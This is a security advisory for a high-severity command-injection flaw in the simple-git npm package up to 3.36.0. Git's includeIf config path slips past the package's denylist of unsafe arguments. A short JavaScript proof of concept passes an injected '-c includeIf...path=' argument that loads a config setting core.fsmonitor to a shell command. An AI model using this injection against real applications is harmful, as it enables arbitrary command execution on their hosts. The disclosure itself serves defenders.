---
title: 'RCE in simple-git 3.36.0 via customArgs include.path; pending PR #1167 fix misses the includeIf variant'
summary: If an app passes untrusted arguments to simple-git, includeIf can load a git config file of the attacker's choosing, and that file runs the commands the guard is meant to block.
ghsa: GHSA-g4wm-2vf7-vfgr
cve: CVE-2026-102826
repo: steveukx/git-js
severity: high
cvss: CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H
score: 8.1
cwes: [CWE-77, CWE-78]
ecosystem: npm
packages:
  - { name: simple-git, affected: '<= 3.36.0', patched: 4.0.0 }
fixes:
  - https://github.com/steveukx/git-js/pull/1193
credits:
  - { login: NotAFlightRisk, role: finder }
  - { login: bhaswanthc, role: finder }
  - { login: lissy93, role: finder }
  - { login: steveukx, role: remediation_developer }
timeline:
  - { date: 2026-09-22, event: reported }
  - { date: 2026-09-23, event: patched }
  - { date: 2026-09-25, event: released, note: 4.0.0 }
  - { date: 2026-09-26, event: triaged }
  - { date: 2026-09-26, event: published }
  - { date: 2026-09-29, event: cve }
  - { date: 2026-10-05, event: reviewed }
links:
  - { label: 4.0.0 release notes, url: 'https://github.com/steveukx/git-js/releases/tag/simple-git%404.0.0' }
---

## Summary

simple-git runs native git and, by default, blocks a list of dangerous inline config keys (`blockUnsafeOperationsPlugin`, backed by `@simple-git/argv-parser`'s `vulnerabilityCheck`) so that untrusted arguments passed to `git.raw`, `git.clone`, `git.pull` or `git.addRemote` can't turn into command execution. The denylist matches specific keys like `core.sshCommand`, `core.fsmonitor` and `protocol.allow`.

Git also honours `includeIf.<condition>.path` on the command line: `-c includeIf.gitdir:/**.path=<file>` loads an arbitrary git config file whenever the condition matches (a `gitdir:/**` pattern matches any absolute repo path). The denylist has no entry for `includeIf`, so an attacker who controls arguments can load a config file that sets any of the already-blocked keys and reach command execution the guard is meant to prevent.

## Proof of concept

Published `simple-git@3.36.0` (with `@simple-git/argv-parser@1.1.1`), default config:

```js
const fs = require('fs');
const { execSync } = require('child_process');
const simpleGit = require('simple-git').simpleGit;

const dir = fs.mkdtempSync('/tmp/sg-');
execSync('git init -q', { cwd: dir });
const evil = dir + '/evil.cfg';
fs.writeFileSync(evil, '[core]\n\tfsmonitor = touch ' + dir + '/PWNED\n');

const git = simpleGit(dir);

// Blocked, as designed:
await git.raw(['-c', 'core.fsmonitor=touch x', 'status']); // throws "unsafe"

// Not blocked; the included file's core.fsmonitor runs on `git status`:
await git.raw(['-c', 'includeIf.gitdir:/**.path=' + evil, 'status']);
console.log(fs.existsSync(dir + '/PWNED')); // true
```

The direct `core.fsmonitor` override is rejected; the same setting delivered through `includeIf` runs and creates `PWNED`.

## Impact

An application that forwards untrusted arguments into a simple-git operation (the case this guard exists for) can be steered to load an attacker-chosen git config file and execute arbitrary commands, defeating the default protection.

## Scope

The attacker needs a git config file with attacker-influenced contents at a path they can name. This is the same precondition as the maintainer's own `allowUnsafeInclude` / `include.path` category. `include.path` was added to the denylist on `main` (unreleased), but `includeIf.<condition>.path` is absent from both the published version and `main`.
